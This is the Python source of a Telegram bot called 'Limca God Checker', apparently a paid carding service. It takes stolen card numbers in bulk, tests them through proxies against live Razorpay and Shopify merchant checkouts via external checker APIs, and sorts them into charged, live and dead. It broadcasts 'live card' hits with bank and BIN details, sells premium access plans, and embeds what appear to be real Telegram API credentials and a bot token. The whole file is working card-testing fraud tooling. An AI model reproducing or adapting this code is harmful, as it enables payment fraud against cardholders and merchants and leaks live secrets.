"""
╔═══════════════════════════════════════════════════════════════════════════════╗
║                                                                               ║
║     💎  LIMCA GOD CHECKER – PREMIUM EMOJIS FIXED  💎                          ║
║                                                                               ║
║     ✨ All messages now display Telegram Premium animated emojis ✨           ║
║                                                                               ║
╚═══════════════════════════════════════════════════════════════════════════════╝
"""

import asyncio
import aiohttp
import aiofiles
import os
import random
import time
import json
import re
from datetime import datetime
from telethon import TelegramClient, events, Button
from telethon.tl.functions.channels import GetParticipantRequest

# ================================
# 🌐 GATEWAY CONFIGURATION
# ================================
GATEWAYS = {
    "default": {
        "name": "𝑫𝒆𝒇𝒂𝒖𝒍𝒕",
        "api_url": "https://notfrrx-razorpay.up.railway.app/rz?cc={cc}&url=https://razorpay.me/@mstechnomedia&amount=1&proxy={proxy}",
        "type": "razorpay",
        "emoji": "⚡"
    },
    "rozapay": {
        "name": "𝑹𝑶𝒁𝑨𝑷𝑨𝒀 ₹1",
        "api_url": "https://notfrrx-razorpay.up.railway.app/rz?cc={cc}&url=https://razorpay.me/@mstechnomedia&amount=1&proxy={proxy}",
        "type": "razorpay",
        "emoji": "💎"
    },
    "rozapay50": {
        "name": "𝑹𝑶𝒁𝑨𝑷𝑨𝒀 ₹50",
        "api_url": "https://notfrrx-razorpay.up.railway.app/rz?cc={cc}&url=https://razorpay.me/@innatemind&amount=50&proxy={proxy}",
        "type": "razorpay",
        "emoji": "💰"
    },
    "shopify": {
        "name": "𝑺𝒉𝒐𝒑𝒊𝒇𝒚",
        "api_urls": [
            "https://web-production-d5e9b.up.railway.app/shopii?site={url}&cc={cc}&proxy={proxy}",
            "http://62.72.20.10:8081/?{cc}&url={url}&proxy={proxy}"
        ],
        "type": "shopify",
        "emoji": "🛍️"
    }
}
DEFAULT_GATEWAY = "default"

# ================================
# 🎨 TELEGRAM PREMIUM EMOJIS – WORKING IDs
# ================================
PREMIUM_EMOJI_IDS = {
    "✅": "6023660820544623088",    # ✨ Multi Sparkles (Glowing)
    "🔥": "5999340396432333728",    # 🔥 Purple Flame Heart
    "❌": "6037570896766438989",    # 💀 White Skull (Dark Glow)
    "⚡": "6026367225466720832",    # ⚡ Yellow Lightning Bolt
    "💳": "5971944878815317190",    # 💫 Floating Color Dots
    "💠": "5971837723676249096",    # 🌀 Neon Circle Rings
    "📝": "6023660820544623088",    # ✨
    "🌐": "6026367225466720832",    # ⚡
    "🎯": "5974235702701853774",    # 🟠🟡🟢 Triple Ring Loader
    "🤖": "6057466460886799210",    # 😼 Dark Cat Face
    "🤵": "4949560993840629085",    # 🧠 Golden Maze
    "💰": "5971944878815317190",    # 💫
    "⏸️": "6001440193058444284",    # ⚙️ Arc Reactor
    "▶️": "6285315214673975495",    # ➡️ Neon Arrow Right
    "🛑": "5420323339723881652",    # ⚠️ Red Warning Triangle
    "📊": "5971837723676249096",    # 🌀
    "📦": "6066395745139824604",    # 🎀 Neon Pink Bow
    "📋": "5974235702701853774",    # Triple Ring
    "🔄": "5971837723676249096",    # 🌀
    "⏳": "5971837723676249096",    # 🌀
    "🚀": "6282977077427702833",    # 🎉 Color Confetti
    "⚠️": "5420323339723881652",    # ⚠️ Red Warning Triangle
    "💎": "6023660820544623088",    # ✨
    "👑": "5893473283696759404",    # 👑 Glowing Crown
    "💥": "5424972470023104089",    # 🔥 Fire
    "🎉": "5461151367559141950",    # 🎉 Party Popper
    "🔮": "6023660820544623088",    # ✨
    "🪄": "6023660820544623088",
    "🌟": "6023660820544623088",
    "💸": "5409048419211682843"     # 💰 Money Bag
}

def premium_emoji(text):
    """Replace standard emojis with Telegram Premium custom emojis (fallback to normal if ID fails)."""
    if not text:
        return text
    placeholders = []
    result = text
    for i, (emoji, doc_id) in enumerate(PREMIUM_EMOJI_IDS.items()):
        placeholder = f"\x00PE{i:02d}\x00"
        placeholders.append((placeholder, doc_id, emoji))
        result = result.replace(emoji, placeholder)
    for placeholder, doc_id, emoji in placeholders:
        # Use the custom emoji tag – if the client doesn't support it, it falls back to the original emoji
        result = result.replace(placeholder, f'<tg-emoji emoji-id="{doc_id}">{emoji}</tg-emoji>')
    return result

# ================================
# 🔧 BOT CREDENTIALS
# ================================
API_ID = 35036633
API_HASH = "94c22d4cd3b82ed1e8287292fa9a3827"
BOT_TOKEN = "8623454780:AAEh8BOpeFYQfXiOQ6ExIdpPeI5mhgPowdM"
ADMIN_IDS = [7734153365, 8484228345]

# ================================
# 📁 FILES
# ================================
PREMIUM_FILE = 'premium.txt'
SITES_FILE = 'sites.txt'
PROXY_FILE = 'proxy.txt'
CONFIG_FILE = 'config.json'
SESSION_FILE = 'limca_session'

DEFAULT_CONFIG = {
    "required_channel_id": None,
    "required_group_id": None,
    "start_image_url": "https://i.ibb.co/Y2Qk0cK/limca-god-checker.jpg",
    "hit_group_id": None
}

active_sessions = {}

# ================================
# 🧰 HELPER FUNCTIONS
# ================================
def fancy_text(text, style="bold"):
    if style == "bold":
        return ''.join(chr(0x1D5D4 + ord(c) - 0x41) if 'A' <= c <= 'Z' else
                       chr(0x1D5EE + ord(c) - 0x61) if 'a' <= c <= 'z' else c for c in text)
    elif style == "italic":
        return ''.join(chr(0x1D608 + ord(c) - 0x41) if 'A' <= c <= 'Z' else
                       chr(0x1D622 + ord(c) - 0x61) if 'a' <= c <= 'z' else c for c in text)
    elif style == "script":
        return ''.join(chr(0x1D4D0 + ord(c) - 0x41) if 'A' <= c <= 'Z' else
                       chr(0x1D4EA + ord(c) - 0x61) if 'a' <= c <= 'z' else c for c in text)
    return text

def get_file_lines(filepath):
    if not os.path.exists(filepath):
        return []
    with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
        return [line.strip() for line in f if line.strip()]

def load_sites():
    return get_file_lines(SITES_FILE)

def load_proxies():
    return get_file_lines(PROXY_FILE)

def load_premium_users():
    return get_file_lines(PREMIUM_FILE)

def is_premium(user_id):
    return str(user_id) in load_premium_users()

def is_admin(user_id):
    return user_id in ADMIN_IDS

def extract_cc(text):
    pattern = r'(\d{15,16})\|(\d{2})\|(\d{2,4})\|(\d{3,4})'
    matches = re.findall(pattern, text)
    cards = []
    for card, month, year, cvv in matches:
        if len(year) == 2:
            year = '20' + year
        cards.append(f"{card}|{month}|{year}|{cvv}")
    return cards

_DEAD_INDICATORS = ('timeout', 'cloudflare', 'connection failed', '502', '503', 'site dead', 'no product')
def is_dead_site_error(msg):
    if not msg:
        return True
    return any(k in str(msg).lower() for k in _DEAD_INDICATORS)

async def get_bin_info(card_num):
    try:
        bin_num = card_num[:6]
        async with aiohttp.ClientSession() as session:
            async with session.get(f'https://bins.antipublic.cc/bins/{bin_num}') as res:
                if res.status == 200:
                    data = await res.json()
                    return (data.get('brand','-'), data.get('type','-'), data.get('level','-'),
                            data.get('bank','-'), data.get('country_name','-'), data.get('country_flag',''))
    except:
        pass
    return '-','-','-','-','-',''

async def check_card_with_gateway(card, site, proxy, gateway_name):
    gw = GATEWAYS.get(gateway_name, GATEWAYS[DEFAULT_GATEWAY])
    if gw["type"] == "razorpay":
        url = gw["api_url"].format(cc=card, url=site, proxy=proxy)
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(url, timeout=60) as resp:
                    data = await resp.json(content_type=None)
            resp_msg = data.get('Response','')
            price = data.get('Price','-')
            gate = data.get('Gate', gw["name"])
            if is_dead_site_error(resp_msg):
                return {'status':'Site Error','message':resp_msg,'card':card,'retry':True,'gateway':gate,'price':price}
            low = resp_msg.lower()
            if 'charged' in low or 'order completed' in low:
                return {'status':'Charged','message':resp_msg,'card':card,'site':site,'gateway':gate,'price':price}
            if 'thank you' in low or 'payment successful' in low:
                return {'status':'Charged','message':resp_msg,'card':card,'site':site,'gateway':gate,'price':price}
            if any(k in low for k in ['approved','insufficient_funds','invalid_cvv','incorrect_cvc']):
                return {'status':'Approved','message':resp_msg,'card':card,'site':site,'gateway':gate,'price':price}
            return {'status':'Dead','message':resp_msg,'card':card,'site':site,'gateway':gate,'price':price}
        except Exception as e:
            return {'status':'Dead','message':str(e),'card':card,'gateway':'Unknown','price':'-'}
    else:  # Shopify with fallback
        for api_url in gw["api_urls"]:
            url = api_url.format(cc=card, url=site, proxy=proxy)
            try:
                async with aiohttp.ClientSession() as session:
                    async with session.get(url, timeout=60) as resp:
                        data = await resp.json(content_type=None)
                resp_msg = data.get('Response','')
                price = data.get('Price','-')
                gate = data.get('Gate', gw["name"])
                if is_dead_site_error(resp_msg):
                    continue
                low = resp_msg.lower()
                if 'charged' in low or 'order completed' in low:
                    return {'status':'Charged','message':resp_msg,'card':card,'site':site,'gateway':gate,'price':price}
                if 'thank you' in low or 'payment successful' in low:
                    return {'status':'Charged','message':resp_msg,'card':card,'site':site,'gateway':gate,'price':price}
                if any(k in low for k in ['approved','insufficient_funds','invalid_cvv','incorrect_cvc']):
                    return {'status':'Approved','message':resp_msg,'card':card,'site':site,'gateway':gate,'price':price}
                return {'status':'Dead','message':resp_msg,'card':card,'site':site,'gateway':gate,'price':price}
            except Exception:
                continue
        return {'status':'Dead','message':'All APIs failed','card':card,'gateway':'Unknown','price':'-'}

async def check_card_with_retry(card, sites, proxies, gateway_name, max_retries=2):
    if not sites or not proxies:
        return {'status':'Dead','message':'No sites/proxies','card':card}
    for _ in range(max_retries):
        site = random.choice(sites)
        proxy = random.choice(proxies)
        res = await check_card_with_gateway(card, site, proxy, gateway_name)
        if not res.get('retry'):
            return res
        await asyncio.sleep(0.3)
    return {'status':'Dead','message':'Max retries','card':card}

async def load_config():
    if os.path.exists(CONFIG_FILE):
        async with aiofiles.open(CONFIG_FILE, 'r') as f:
            content = await f.read()
            return json.loads(content)
    return DEFAULT_CONFIG.copy()

async def save_config(config):
    async with aiofiles.open(CONFIG_FILE, 'w') as f:
        await f.write(json.dumps(config, indent=4))

async def is_user_joined(bot, user_id, chat_id):
    if not chat_id:
        return True
    try:
        if isinstance(chat_id, str):
            entity = await bot.get_entity(chat_id)
            chat_id = entity.id
        await bot(GetParticipantRequest(channel=chat_id, participant=user_id))
        return True
    except Exception:
        return False

# ================================
# 📨 MASS CHECK CORE
# ================================
async def send_hit_notification(bot, user_id, result, hit_type, gateway_name):
    brand,btype,level,bank,country,flag = await get_bin_info(result['card'].split('|')[0])
    msg = f"""✨💎 <b>𝐋𝐈𝐌𝐂𝐀 𝐇𝐈𝐓</b> 💎✨
━━━━━━━━━━━━━━━━━
✅ {fancy_text('Status', 'bold')}: {hit_type}
💳 {fancy_text('Card', 'bold')}: <code>{result['card']}</code>
📝 {fancy_text('Response', 'bold')}: {result['message'][:100]}
🌐 {fancy_text('Gateway', 'bold')}: {result.get('gateway','?')} | 💰 {result.get('price','-')}
━━━━━━━━━━━━━━━━━
🎯 {fancy_text('BIN', 'bold')}: {brand} - {btype} - {level}
🏦 {fancy_text('Bank', 'bold')}: {bank}
🌍 {fancy_text('Country', 'bold')}: {country} {flag}
🤖 @LimcaGodCheckerBot"""
    try:
        await bot.send_message(user_id, premium_emoji(msg), parse_mode='html')
    except:
        pass

async def send_group_hit(bot, event, result, gateway_name):
    card = result['card']
    price = result.get('price', '-')
    status = result['status']
    brand, btype, level, bank, country, flag = await get_bin_info(card.split('|')[0])
    user_mention = f"[{fancy_text('User', 'bold')}](tg://user?id={event.sender_id})"
    msg_text = f"""🔥💎 <b>𝐋𝐈𝐕𝐄 𝐂𝐀𝐑𝐃 𝐅𝐑𝐎𝐌 𝐁𝐎𝐓</b> 💎🔥

<b>📌 {fancy_text('Card', 'bold')} ></b> <code>{card}</code>

<b>📊 {fancy_text('Status', 'bold')} ></b> <code>{status} - {price}</code>

<b>✅ {fancy_text('Success', 'bold')} ></b> <a href="https://t.me/{bot.get_me().username}">🔗 Open Link</a>

<b>🏷️ {fancy_text('BIN', 'bold')} ></b> <code>{brand} – {btype} – {level}</code>
<b>🏦 {fancy_text('Bank', 'bold')} ></b> <code>{bank}</code>
<b>🌍 {fancy_text('Country', 'bold')} ></b> <code>{country} {flag}</code>

<b>👤 {fancy_text('User', 'bold')} ></b> {user_mention}"""
    config = await load_config()
    hit_group = config.get("hit_group_id")
    if event.is_group:
        await event.reply(premium_emoji(msg_text), parse_mode='html', link_preview=False)
    elif hit_group:
        await bot.send_message(hit_group, premium_emoji(msg_text), parse_mode='html', link_preview=False)

async def update_progress_msg(bot, user_id, msg_id, results, gateway_name):
    elapsed = int(time.time() - results['start_time'])
    h,m,s = elapsed//3600, (elapsed%3600)//60, elapsed%60
    text = f"""⚙️💎 <b>𝐋𝐈𝐌𝐂𝐀 𝐏𝐑𝐎𝐆𝐑𝐄𝐒𝐒</b> 💎⚙️
━━━━━━━━━━━━━━━━━
✅ {fancy_text('Charged', 'bold')}: {len(results['charged'])} | 🔥 {fancy_text('Live', 'bold')}: {len(results['approved'])} | ❌ {fancy_text('Dead', 'bold')}: {len(results['dead'])}
📊 {fancy_text('Checked', 'bold')}: {results['checked']}/{results['total']}
⏱️ {fancy_text('Time', 'bold')}: {h}h {m}m {s}s
━━━━━━━━━━━━━━━━━
🕹️ {fancy_text('Use buttons to control', 'italic')}"""
    buttons = [
        [Button.inline("⏸️ Pause", b"pause"), Button.inline("▶️ Resume", b"resume")],
        [Button.inline("🛑 Stop", b"stop")]
    ]
    try:
        await bot.edit_message(user_id, msg_id, premium_emoji(text), buttons=buttons, parse_mode='html')
    except:
        pass

async def send_final_results(bot, user_id, results, gateway_name):
    elapsed = int(time.time() - results['start_time'])
    h,m,s = elapsed//3600, (elapsed%3600)//60, elapsed%60
    hits = ""
    for r in results['charged'][:5]:
        hits += f"✅ <code>{r['card']}</code>\n"
    for r in results['approved'][:5]:
        hits += f"🔥 <code>{r['card']}</code>\n"
    if not hits:
        hits = "No hits"
    summary = f"""🏁💎 <b>𝐋𝐈𝐌𝐂𝐀 𝐂𝐎𝐌𝐏𝐋𝐄𝐓𝐄</b> 💎🏁
━━━━━━━━━━━━━━━━━
📊 {fancy_text('Total', 'bold')}: {results['total']} | ✅ {fancy_text('Charged', 'bold')}: {len(results['charged'])} | 🔥 {fancy_text('Live', 'bold')}: {len(results['approved'])} | ❌ {fancy_text('Dead', 'bold')}: {len(results['dead'])}
⏱️ {fancy_text('Time', 'bold')}: {h}h {m}m {s}s
━━━━━━━━━━━━━━━━━
🎯 {fancy_text('Hits', 'bold')}:
{hits}
🤖 @LimcaGodCheckerBot"""
    await bot.send_message(user_id, premium_emoji(summary), parse_mode='html')
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"limca_{user_id}_{timestamp}.txt"
    async with aiofiles.open(filename,'w') as f:
        for r in results['charged']:
            await f.write(f"CHARGED: {r['card']} | {r.get('price','-')} | {r.get('site','')}\n")
        for r in results['approved']:
            await f.write(f"APPROVED: {r['card']} | {r.get('price','-')} | {r.get('site','')}\n")
    await bot.send_file(user_id, filename, caption="📦 Full results")
    os.remove(filename)

async def run_mass_check(bot, event, cards, gateway_name, label):
    user_id = event.sender_id
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ Premium only"), parse_mode='html')
        return
    sites, proxies = load_sites(), load_proxies()
    if not sites or not proxies:
        await event.reply(premium_emoji("❌ No sites/proxies"), parse_mode='html')
        return

    status_msg = await event.reply(premium_emoji(f"🔄 Starting {label}..."))
    session_key = f"{user_id}_{status_msg.id}"
    active_sessions[session_key] = {'paused': False}

    results = {'charged':[], 'approved':[], 'dead':[], 'total':len(cards), 'checked':0, 'start_time':time.time()}
    queue = asyncio.Queue()
    for c in cards:
        queue.put_nowait(c)

    async def worker():
        while not queue.empty() and session_key in active_sessions:
            if active_sessions[session_key].get('paused'):
                await asyncio.sleep(1)
                continue
            try:
                card = queue.get_nowait()
            except:
                break
            current_sites = load_sites()
            current_proxies = load_proxies()
            if not current_sites or not current_proxies:
                break
            res = await check_card_with_retry(card, current_sites, current_proxies, gateway_name, max_retries=2)
            results['checked'] += 1
            if res['status'] == 'Charged':
                results['charged'].append(res)
                await send_hit_notification(bot, user_id, res, 'Charged', gateway_name)
                await send_group_hit(bot, event, res, GATEWAYS.get(gateway_name,{}).get('name',gateway_name))
            elif res['status'] == 'Approved':
                results['approved'].append(res)
                await send_hit_notification(bot, user_id, res, 'Approved', gateway_name)
            else:
                results['dead'].append(res)
            queue.task_done()
            if results['checked'] % 5 == 0 or results['checked'] == results['total']:
                await update_progress_msg(bot, user_id, status_msg.id, results, gateway_name)
    workers = [asyncio.create_task(worker()) for _ in range(10)]
    await asyncio.gather(*workers, return_exceptions=True)
    if session_key in active_sessions:
        del active_sessions[session_key]
    await status_msg.delete()
    await send_final_results(bot, user_id, results, gateway_name)

# ================================
# 🎛️ MAIN BOT with All Handlers
# ================================
async def main():
    bot = TelegramClient(SESSION_FILE, API_ID, API_HASH)
    await bot.start(bot_token=BOT_TOKEN)
    print("✅ LIMCA GOD CHECKER – PREMIUM EMOJIS FIXED")
    print(f"   Admins: {', '.join(str(uid) for uid in ADMIN_IDS)}")
    print("   Session auto-created | Premium emojis enabled")

    # ---------- Force Join ----------
    async def force_join_check(event):
        user_id = event.sender_id
        if user_id in ADMIN_IDS:
            return True
        config = await load_config()
        req_channel = config.get("required_channel_id")
        req_group = config.get("required_group_id")
        channel_ok = await is_user_joined(bot, user_id, req_channel) if req_channel else True
        group_ok = await is_user_joined(bot, user_id, req_group) if req_group else True
        if channel_ok and group_ok:
            return True
        buttons = []
        if req_channel:
            link = req_channel if str(req_channel).startswith('@') else f"https://t.me/{req_channel}" if not str(req_channel).isdigit() else f"https://t.me/c/{str(req_channel)[4:]}"
            buttons.append([Button.url("📢 Join Channel", link)])
        if req_group:
            link = req_group if str(req_group).startswith('@') else f"https://t.me/{req_group}" if not str(req_group).isdigit() else f"https://t.me/c/{str(req_group)[4:]}"
            buttons.append([Button.url("👥 Join Group", link)])
        buttons.append([Button.inline("✅ I've Joined", b"check_join")])
        text = "🔒 **Access Restricted**\n\nYou must join our required chats to use this bot.\n\nClick below to join and then click 'I've Joined'."
        await event.reply(premium_emoji(text), buttons=buttons, parse_mode='html')
        return False

    # ---------- Callbacks ----------
    @bot.on(events.CallbackQuery(data=b"check_join"))
    async def check_join_callback(event):
        user_id = event.sender_id
        if user_id in ADMIN_IDS:
            await event.answer("Admin access granted", alert=True)
            await event.edit("✅ Access granted!")
            return
        config = await load_config()
        req_channel = config.get("required_channel_id")
        req_group = config.get("required_group_id")
        channel_ok = await is_user_joined(bot, user_id, req_channel) if req_channel else True
        group_ok = await is_user_joined(bot, user_id, req_group) if req_group else True
        if channel_ok and group_ok:
            await event.answer("✅ Verified! You can now use the bot.", alert=True)
            await event.edit("✅ Access granted! Send /start to begin.")
        else:
            await event.answer("❌ You haven't joined all required chats yet.", alert=True)

    @bot.on(events.CallbackQuery(data=b"pause"))
    async def pause_cb(event):
        uid = event.sender_id
        for key in active_sessions:
            if key.startswith(f"{uid}_"):
                active_sessions[key]['paused'] = True
                await event.answer("⏸️ Paused")
                return
        await event.answer("No active session", alert=True)

    @bot.on(events.CallbackQuery(data=b"resume"))
    async def resume_cb(event):
        uid = event.sender_id
        for key in active_sessions:
            if key.startswith(f"{uid}_"):
                active_sessions[key]['paused'] = False
                await event.answer("▶️ Resumed")
                return
        await event.answer("No active session", alert=True)

    @bot.on(events.CallbackQuery(data=b"stop"))
    async def stop_cb(event):
        uid = event.sender_id
        for key in list(active_sessions.keys()):
            if key.startswith(f"{uid}_"):
                del active_sessions[key]
                await event.answer("🛑 Stopped")
                return
        await event.answer("No active session", alert=True)

    @bot.on(events.CallbackQuery(data=b"menu_commands"))
    async def cmd_menu(event):
        await event.answer()
        text = f"""📋 {fancy_text('𝐂𝐎𝐌𝐌𝐀𝐍𝐃𝐒', 'bold')} 📋
━━━━━━━━━━━━━━━━━
`/cc` – {fancy_text('Default gateway', 'italic')}
`/rz` – {fancy_text('Rozapay ₹1', 'italic')}
`/rz50` – {fancy_text('Rozapay ₹50', 'italic')}
`/sh` – {fancy_text('Shopify (Primary + Fallback)', 'italic')}
`/chk` – {fancy_text('Mass check (default)', 'italic')}
`/rzchk` – {fancy_text('Mass Rozapay', 'italic')}
`/shchk` – {fancy_text('Mass Shopify', 'italic')}
`/msh` – {fancy_text('Alias for Shopify mass', 'italic')}
`/mrz` – {fancy_text('Alias for Rozapay mass', 'italic')}
`/gen` – {fancy_text('Generate test cards', 'italic')}
`/addsite` – {fancy_text('Admin only', 'italic')}
`/proxy` – {fancy_text('Manage proxies', 'italic')}
`/site` – {fancy_text('Manage sites', 'italic')}
━━━━━━━━━━━━━━━━━
📌 Use /start to return here"""
        await event.edit(premium_emoji(text), buttons=[[Button.inline("◀ Back", b"back_main")]], parse_mode='html')

    @bot.on(events.CallbackQuery(data=b"menu_mass"))
    async def mass_menu(event):
        await event.answer()
        text = "📦 **Mass Check Options**\nChoose gateway:"
        buttons = [
            [Button.inline("⚡ Default", b"mass_default")],
            [Button.inline("💎 Rozapay ₹1", b"mass_rozapay")],
            [Button.inline("💰 Rozapay ₹50", b"mass_rozapay50")],
            [Button.inline("🛍️ Shopify (Primary+Fallback)", b"mass_shopify")],
            [Button.inline("◀ Back", b"back_main")]
        ]
        await event.edit(premium_emoji(text), buttons=buttons, parse_mode='html')

    @bot.on(events.CallbackQuery(data=b"menu_auto"))
    async def auto_menu(event):
        await event.answer("🤖 Auto checker coming soon", alert=True)

    @bot.on(events.CallbackQuery(data=b"menu_tools"))
    async def tools_menu(event):
        await event.answer()
        text = "🛠️ **Tools**\n- `/proxy` – test/clean proxies\n- `/site` – test/clean sites\n- `/addsite` – add new Shopify site (admin)"
        await event.edit(premium_emoji(text), buttons=[[Button.inline("◀ Back", b"back_main")]], parse_mode='html')

    @bot.on(events.CallbackQuery(data=b"menu_channel"))
    async def channel_menu(event):
        await event.answer()
        text = "📢 **Join our channel**\n@LimcaGodCheckerChannel (replace with your real link)"
        await event.edit(premium_emoji(text), buttons=[[Button.inline("◀ Back", b"back_main")]], parse_mode='html')

    @bot.on(events.CallbackQuery(data=b"menu_plans"))
    async def plans_menu(event):
        await event.answer()
        text = """💎 **Premium Plans** 💎
━━━━━━━━━━━━━━━━━
💰 **$5** – 1 Week Access
💰 **$10** – 1 Month Access
💰 **$25** – 1 Month Unlimited Access

✅ Full gateway access (Shopify, Rozapay)
✅ Mass check up to 5000 cards
✅ Priority support
✅ No cooldown

━━━━━━━━━━━━━━━━━
📲 **To buy, contact:** @Cb_god_limca

Click below to message directly."""
        buttons = [
            [Button.url("📲 Contact @Cb_god_limca", "https://t.me/Cb_god_limca")],
            [Button.inline("◀ Back", b"back_main")]
        ]
        await event.edit(premium_emoji(text), buttons=buttons, parse_mode='html')

    @bot.on(events.CallbackQuery(data=b"menu_admin"))
    async def admin_menu(event):
        if not is_admin(event.sender_id):
            await event.answer("Admin only!", alert=True)
            return
        await event.answer()
        text = """⚙️ **Admin Configuration**

Set required channel/group for force join.
Set start image URL.
Set hit notification group.

Use these commands:
`/setchannel @username` or channel ID
`/setgroup @username` or group ID
`/setstartimage <URL>`
`/sethitgroup <group_id>`
`/showconfig` – view current settings
"""
        await event.edit(premium_emoji(text), buttons=[[Button.inline("◀ Back", b"back_main")]], parse_mode='html')

    @bot.on(events.CallbackQuery(data=b"mass_default"))
    async def mass_default_cb(event):
        await event.answer("Send a .txt file with cards (reply to this message)")
        await event.reply("Use `/chk` command replying to a .txt file", parse_mode='html')

    @bot.on(events.CallbackQuery(data=b"mass_rozapay"))
    async def mass_rz_cb(event):
        await event.reply("Use `/rzchk` command replying to a .txt file", parse_mode='html')

    @bot.on(events.CallbackQuery(data=b"mass_rozapay50"))
    async def mass_rz50_cb(event):
        await event.reply("Use `/rz50chk` command replying to a .txt file", parse_mode='html')

    @bot.on(events.CallbackQuery(data=b"mass_shopify"))
    async def mass_sh_cb(event):
        await event.reply("Use `/shchk` command replying to a .txt file", parse_mode='html')

    @bot.on(events.CallbackQuery(data=b"back_main"))
    async def back_main(event):
        await event.answer()
        await start_msg(event)

    # ---------- Start Message with Image & Aesthetic UI ----------
    async def start_msg(event):
        config = await load_config()
        start_image = config.get("start_image_url")
        text = f"""✨💎 <b>{fancy_text('𝐋𝐈𝐌𝐂𝐀 𝐆𝐎𝐃 𝐂𝐇𝐄𝐂𝐊𝐄𝐑', 'bold')}</b> 💎✨
*{fancy_text('Welcome To Limca God 1.2', 'italic')}*  

{fancy_text('Info: Limca God is a professional checker designed for you with Fit Check, Normal Check, Plain Check and more', 'script')}  

✨ {fancy_text('Select Menu Below And Feel The Quality!', 'bold')} 😊"""
        buttons = [
            [Button.inline("📋 Commands", b"menu_commands")],
            [Button.inline("📦 Mass Cmd", b"menu_mass"), Button.inline("🤖 Auto Cmd", b"menu_auto")],
            [Button.inline("🛠️ Tools", b"menu_tools"), Button.inline("📢 Channel", b"menu_channel")],
            [Button.inline("💎 Premium Plans", b"menu_plans")],
            [Button.inline("⚙️ Admin Config", b"menu_admin")]
        ]
        if start_image:
            try:
                await event.reply(premium_emoji(text), file=start_image, buttons=buttons, parse_mode='html')
                return
            except:
                pass
        await event.reply(premium_emoji(text), buttons=buttons, parse_mode='html')

    @bot.on(events.NewMessage(pattern='/start'))
    async def start_cmd(event):
        if not await force_join_check(event):
            return
        await start_msg(event)

    # ---------- Single Check ----------
    async def single_check(event, gateway_name):
        user_id = event.sender_id
        if not await force_join_check(event):
            return
        if not is_premium(user_id):
            await event.reply(premium_emoji("❌ Premium only"), parse_mode='html')
            return
        parts = event.raw_text.split(maxsplit=1)
        if len(parts) < 2:
            await event.reply(premium_emoji(f"Usage: `/{event.pattern_match.string.split()[0]} card|mm|yy|cvv`"), parse_mode='html')
            return
        cards = extract_cc(parts[1])
        if not cards:
            await event.reply(premium_emoji("Invalid card format"), parse_mode='html')
            return
        card = cards[0]
        sites, proxies = load_sites(), load_proxies()
        if not sites or not proxies:
            await event.reply(premium_emoji("No sites/proxies"), parse_mode='html')
            return
        msg = await event.reply(premium_emoji(f"🔄 Checking [{GATEWAYS.get(gateway_name,{}).get('name',gateway_name)}]..."), parse_mode='html')
        res = await check_card_with_retry(card, sites, proxies, gateway_name, max_retries=3)
        brand,btype,level,bank,country,flag = await get_bin_info(card.split('|')[0])
        if res['status'] == 'Charged':
            emoji,status = "✅", "𝐂𝐇𝐀𝐑𝐆𝐄𝐃"
            await send_group_hit(bot, event, res, GATEWAYS.get(gateway_name,{}).get('name',gateway_name))
        elif res['status'] == 'Approved':
            emoji,status = "🔥", "𝐋𝐈𝐕𝐄"
        else:
            emoji,status = "❌", "𝐃𝐄𝐀𝐃"
        result_text = f"""{emoji} <b>{status}</b>
━━━━━━━━━━━━━━━━━
💳 Card: <code>{res['card']}</code>
📝 Response: {res['message'][:100]}
🌐 Gateway: {res.get('gateway','?')} | 💰 {res.get('price','-')}
━━━━━━━━━━━━━━━━━
🎯 BIN: {brand} - {btype} - {level}
🏦 Bank: {bank}
🌍 {country} {flag}
━━━━━━━━━━━━━━━━━
🤖 @LimcaGodCheckerBot"""
        await msg.edit(premium_emoji(result_text), parse_mode='html')

    @bot.on(events.NewMessage(pattern=r'^/cc\s+'))
    async def cc_cmd(event): await single_check(event, "default")
    @bot.on(events.NewMessage(pattern=r'^/rz\s+'))
    async def rz_cmd(event): await single_check(event, "rozapay")
    @bot.on(events.NewMessage(pattern=r'^/rz50\s+'))
    async def rz50_cmd(event): await single_check(event, "rozapay50")
    @bot.on(events.NewMessage(pattern=r'^/sh\s+'))
    async def sh_cmd(event): await single_check(event, "shopify")

    # ---------- Mass Check ----------
    async def mass_check_cmd(event, gateway_name, label):
        if not await force_join_check(event):
            return
        if not event.reply_to_msg_id:
            await event.reply(premium_emoji("Reply to a .txt file"), parse_mode='html')
            return
        reply = await event.get_reply_message()
        if not reply.file or not reply.file.name.endswith('.txt'):
            await event.reply(premium_emoji("Please reply to a .txt file"), parse_mode='html')
            return
        file_path = await reply.download_media()
        async with aiofiles.open(file_path, 'r') as f:
            content = await f.read()
        os.remove(file_path)
        cards = extract_cc(content)
        if not cards:
            await event.reply(premium_emoji("No valid cards"), parse_mode='html')
            return
        if len(cards) > 5000:
            cards = cards[:5000]
        await run_mass_check(bot, event, cards, gateway_name, label)

    @bot.on(events.NewMessage(pattern='/chk$'))
    async def chk_cmd(event): await mass_check_cmd(event, "default", "Default Mass")
    @bot.on(events.NewMessage(pattern='/rzchk$'))
    async def rzchk_cmd(event): await mass_check_cmd(event, "rozapay", "Rozapay Mass")
    @bot.on(events.NewMessage(pattern='/rz50chk$'))
    async def rz50chk_cmd(event): await mass_check_cmd(event, "rozapay50", "Rozapay50 Mass")
    @bot.on(events.NewMessage(pattern='/shchk$'))
    async def shchk_cmd(event): await mass_check_cmd(event, "shopify", "Shopify Mass")
    @bot.on(events.NewMessage(pattern='/msh$'))
    async def msh_cmd(event): await mass_check_cmd(event, "shopify", "Shopify Mass")
    @bot.on(events.NewMessage(pattern='/mrz$'))
    async def mrz_cmd(event): await mass_check_cmd(event, "rozapay", "Rozapay Mass")

    # ---------- Admin Commands ----------
    @bot.on(events.NewMessage(pattern='/setchannel'))
    async def set_channel(event):
        if not is_admin(event.sender_id):
            await event.reply("Admin only")
            return
        parts = event.raw_text.split(maxsplit=1)
        if len(parts) < 2:
            await event.reply("Usage: `/setchannel @username` or `/setchannel -1001234567890`")
            return
        target = parts[1].strip()
        config = await load_config()
        config["required_channel_id"] = target
        await save_config(config)
        await event.reply(f"✅ Required channel set to: {target}")

    @bot.on(events.NewMessage(pattern='/setgroup'))
    async def set_group(event):
        if not is_admin(event.sender_id):
            await event.reply("Admin only")
            return
        parts = event.raw_text.split(maxsplit=1)
        if len(parts) < 2:
            await event.reply("Usage: `/setgroup @username` or `/setgroup -1001234567890`")
            return
        target = parts[1].strip()
        config = await load_config()
        config["required_group_id"] = target
        await save_config(config)
